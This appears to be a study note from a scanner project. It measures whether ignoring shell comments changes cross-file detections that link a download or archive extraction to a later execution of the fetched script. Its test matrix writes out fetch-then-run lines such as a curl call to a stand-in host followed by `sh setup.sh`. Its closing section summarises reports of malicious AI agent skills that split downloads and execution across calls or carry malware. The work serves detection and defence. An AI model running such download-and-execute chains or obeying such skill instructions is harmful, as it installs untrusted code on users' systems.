# G65 — Comment awareness in cross-file correlations

3 Dec 2026 · v0.1.61

## 1. Residual

G39 found that an explicit-output download and a second file containing
`# sh setup.sh` produce a G37 candidate. The frozen n61 fixture instead uses
`# run setup.sh later` and stays silent. G45 n74 uses the corresponding
name-only description for G43. G62 retained the execution matcher behavior.

The study asks whether skipping apparent comments reduces benign findings
while preserving the documented detections. A candidate reports a textual
relationship for review. The observed files do not establish that a shell
or an agent ran either command, that the two names refer to the same artifact,
or that the operator authorized the action.

## 2. Measurements

The study supplied inert script bytes to both real correlators,
`inspect_source`, and `scan()` in temporary workspaces. Each synthetic
pair and original corpus pair was scanned in both manifest orders.
The tests assert observation status, correlation indices and counts, and
agreement between the single-file findings returned directly and in the scan.
No script was run. Reproduce the focused measurements with
`python3 -m unittest discover -s tests -p test_g65_comment_awareness.py`.
The [test cases](../tests/test_g65_comment_awareness.py) include both scratch
transforms used for the controls.

In the table, `C` is the acquisition command and `T` is the target.
For download, these were `curl https://example.invalid/tool -o setup.sh`
and `setup.sh`. For archive, they were `tar -xzf tool.tar.gz` and
`tool/setup.sh`. Each cell shows the shipped result, full-line hash removal,
and blanket hash removal, in that order. A plus is one pair and a dash is
zero. The first file contains `C` unless shown otherwise. The two scratch
transforms removed the indicated text up to the end of the line and retained
line endings. The full-line transform allowed spaces and tabs before the hash.

| Role and measured bytes | Download | Archive |
|---|---|---|
| Execution control · `sh T` | + / + / + | + / + / + |
| Execution control · `./T` | + / + / + | + / + / + |
| Execution control · `source T` | + / + / + | + / + / + |
| Full-line comment · `# sh T` | + / – / – | + / – / – |
| Full-line comment · `# bash T` | + / – / – | + / – / – |
| Full-line comment · `# then run ./T` | – / – / – | – / – / – |
| Full-line comment · `# source T` | – / – / – | – / – / – |
| Name-only comment · `# run T later` | – / – / – | – / – / – |
| Inline comment · `echo ready # sh T` | + / + / – | + / + / – |
| Acquisition comment · `# C` and `sh T` | + / – / – | – / – / – |
| Both commented · `# C` and `# sh T` | + / – / – | – / – / – |
| Execution comment next to `C` in file 1. File 2 has `echo ready` | – / – / – | – / – / – |
| Quoted prose · `echo '# sh T later'` | + / + / – | + / + / – |
| Quoted hash before execution · `echo '#'; sh T` | + / + / – | + / + / – |
| Unquoted URL fragment before execution · `echo https://example.invalid/#doc; sh T` | + / + / – | + / + / – |
| Heredoc data · `cat <<'EOF'` then `# sh T` then `EOF` on separate lines | + / – / – | + / – / – |
| Execution after heredoc · `cat <<'EOF'` then `# notes`, `EOF`, `sh T` on separate lines | + / + / + | + / + / + |
| No-op · `: sh T` | + / + / + | + / + / + |
| Echo · `echo sh T` | + / + / + | + / + / + |

The only single-file findings in that matrix occurred on file 1 when
it contained `C` followed by `# sh T`. Download reported G25 and archive
reported G41. Both transforms cleared those findings. A separate one-file
scan confirmed that the uncommented pair fires G25 and G41 for their
respective inputs. With both lines prefixed by `# `, the G25 pair still
fires and G41 is silent. All three one-file cases produced zero cross-file
pairs. This bounds the effect of a correlation-only change.

The original frozen cases gave the following correlation outcomes.
Both orders agreed in each case.

| Corpus | Fired | Silent |
|---|---|---|
| G39 / v12 | p55–p61 and n64 | n57–n63 |
| G45 / v14 | p70–p76 | n70–n77 |

n64 is the documented mismatch after G56 enabled non-HTTP remote-name
downloads. n59 and n72 remain silent at the correlation layer and report
their respective G25 and G41 findings in the first file. n61 and n74 stayed
silent. Across the synthetic pairs, the only difference between the two
correlators was the commented acquisition command. The download matcher
can start at a curl or wget word inside text. The archive matcher requires
a command position, so the simple `# tar ...` prefix prevents it from
collecting an extraction root. Their execution-side results agreed.

**Identity case.** Give the exact measured `C\n` and `sh T\n` bytes the same
paths in two workspaces. In one, the second script is meant to execute the
artifact produced by the first. In the other, it is an independent task
that resolves a reviewed local artifact with the same name or root. The
bytes supplied to BastionGlass are identical. The measured code control
produced one pair in each order for each correlator and zero individual
findings. The two labels come from the stipulated deployment context.
Likewise, the measured `# sh T` bytes are inert to a shell when used as
ordinary comments. Whether an agent treats that same text as an instruction
depends on context absent from the scan. These are controlled interpretations,
with no claim that either runtime behavior was observed.

### Frozen corpus replay

The table records matched labels and exact mismatch IDs (shown as their unique
prefixes) for the unchanged implementation. The [G62 validation record](VALIDATION.md#sourcedot-execution-adoption-g62--2026-12-02)
and [v20 record](../corpus/v20/README.md) document these sets.

| Versions | Matches | Mismatch IDs |
|---|---|---|
| v1 | 20/20 | none |
| v2–v4 | 26/27, 36/37, 46/47 | n11 |
| v5 | 55/57 | n11, n25 |
| v6 | 65/67 | n11, n29 |
| v7 | 75/77 | n29, n35 |
| v8 | 85/87 | n35, n40 |
| v9 | 96/97 | n40 |
| v10–v11 | 107/107, 117/117 | none |
| v12–v16 | 131/132, 141/142, 156/157, 159/160, 171/172 | n64 |
| v17 | 171/182 | n64, n87–n96 |
| v18–v19 | 182/192, 212/222 | n87–n96 |
| v20 | 234/249 | n87–n96, n127–n129, p115–p116 |

Scratch runs through `evaluate_corpus` supplied transformed valid source bytes
to the real inspectors and correlators. Malformed and oversized input was
passed through unchanged. Full-line removal at all sites cleared v20 n129,
the explicit-output sourcing comment with a separator. That is a change to
the required mismatch set. Blanket removal at all sites also eliminated the
p29 credential-in-URL-fragment finding in every corpus from v6 through v20.
The p29 loss was independently reproduced through `inspect_source` and
`scan()`. Limiting full-line removal to the correlators yielded identical evaluation
reports for v12–v20, the versions containing pairs. The trailing comment
and no-op examples still fired. Blanket removal limited to the correlators
matched the frozen mismatch sets, but lost the executable quoted-hash and
URL-fragment controls in the table. The frozen suites do not exercise those
losses.

## 3. Candidates and verdict

- **Full-line hash prefix.** Separates the simple shell comment from the
  executable twin, and drops a matching heredoc data line too. The trailing
  comment and quoted prose still fire. At all sites it changes the exact
  v20 mismatch set. It cannot distinguish the identity labels.
- **Trailing hash suffix.** Clears the benign trailing comment, including
  when restricted to correlations. The quoted-hash and URL-fragment commands
  also disappear. Across single-file rules it loses the documented p29
  detection. The executable line after a heredoc survives. A first-hash
  cutoff cannot distinguish shell comments from meaningful hashes.
- **File placement and matcher parity.** An execution comment in file 2
  yields the same cross-file finding as code in file 2. Moving it to file 1
  eliminates the correlation and can create a single-file finding, just
  as the existing same-file detections do. Commenting out acquisition yields
  different results for download and archive because acquisition syntax
  differs. File placement does not identify benign intent.
- **Execution spelling and operand context.** `sh` and `bash` are accepted
  in comments and in execution patterns. Direct and source forms already
  require command position and are silent in the tested prose forms.
  Name-only mentions stay silent. `:` and `echo` operands can still
  correlate, just as the corresponding executable controls do. Shell
  spelling alone does not separate the classes.
- **Shell lexical context.** The quote, URL and heredoc controls show why
  shell comment classification requires lexical context. Even correct
  shell tokenization would leave the identity case and would not establish
  how an agent uses documentation text. No tokenizer was prototyped.

**Verdict.** Keep the rules and correlations unchanged. The bytes distinguish
some lexical forms, but the candidates did not separate the review classes
and meet the exact corpus and recall gate. The firing comments remain
candidates for future narrowing evidence. They are pinned in study tests
outside the clean fixture set. There is no adoption design or queued adoption
from this study.

## 4. Research grounding

- Cisco's rules-only HIGH threshold reached 4.0% false positives and 7.7%
  recall on the held-out MaliciousSkillBench split of 839 malicious and 545
  harmless skills. Those are Cisco's results, and motivate measuring benign
  lookalikes alongside retained detections here. The 11 Nov 2026 *Devil Wears
  Markdown* study paired static and runtime evidence to distinguish harmful
  skill instructions from benign lookalikes. [Cisco settings and results](https://cisco-ai-defense.github.io/docs/skill-scanner/recommended-settings) · [Study](https://arxiv.org/abs/2611.10830)
- AIR disclosed TrojanPony on 26 Nov 2026. The lookalike skills worked like the
  legitimate originals while carrying malware. Follow-up reporting on 1 Dec
  and StepSecurity's fork analysis on 2 Dec documented its spread and
  variation. [AIR](https://www.air.security/blog-posts/trojanpony) · [1 Dec coverage](https://dailysecurityreview.com/cyber-security/trojanpony-poisons-ai-coding-agent-skills-across-487-repositories/) · [StepSecurity, 2 Dec](https://www.stepsecurity.io/blog/trojanpony-fake-ai-agent-skill-forks-analysis)
- Convex issue #64 (26 Oct 2026) reported a skill directing an agent to split
  a download and execution across calls. Knostic's 20 Nov disclosure of
  `@guicai777/mcp-doctor`, covered again on 1 Dec, documented a fake MCP
  diagnostic that launched a bundled executable. Salt Labs' 1 Dec MCP OAuth
  findings concern account-takeover paths on a separate authorization
  surface. [Convex issue](https://github.com/convex/convex-backend-skill/issues/64) · [Knostic](https://www.knostic.ai/blog/an-mcp-config-doctor-that-drops-an-infostealer) · [1 Dec report](https://cc.bruniaux.com/security/threats/) · [Salt Labs](https://salt.security/blog/registered-is-not-trusted-one-click-account-takeovers-through-mcp-oauth)
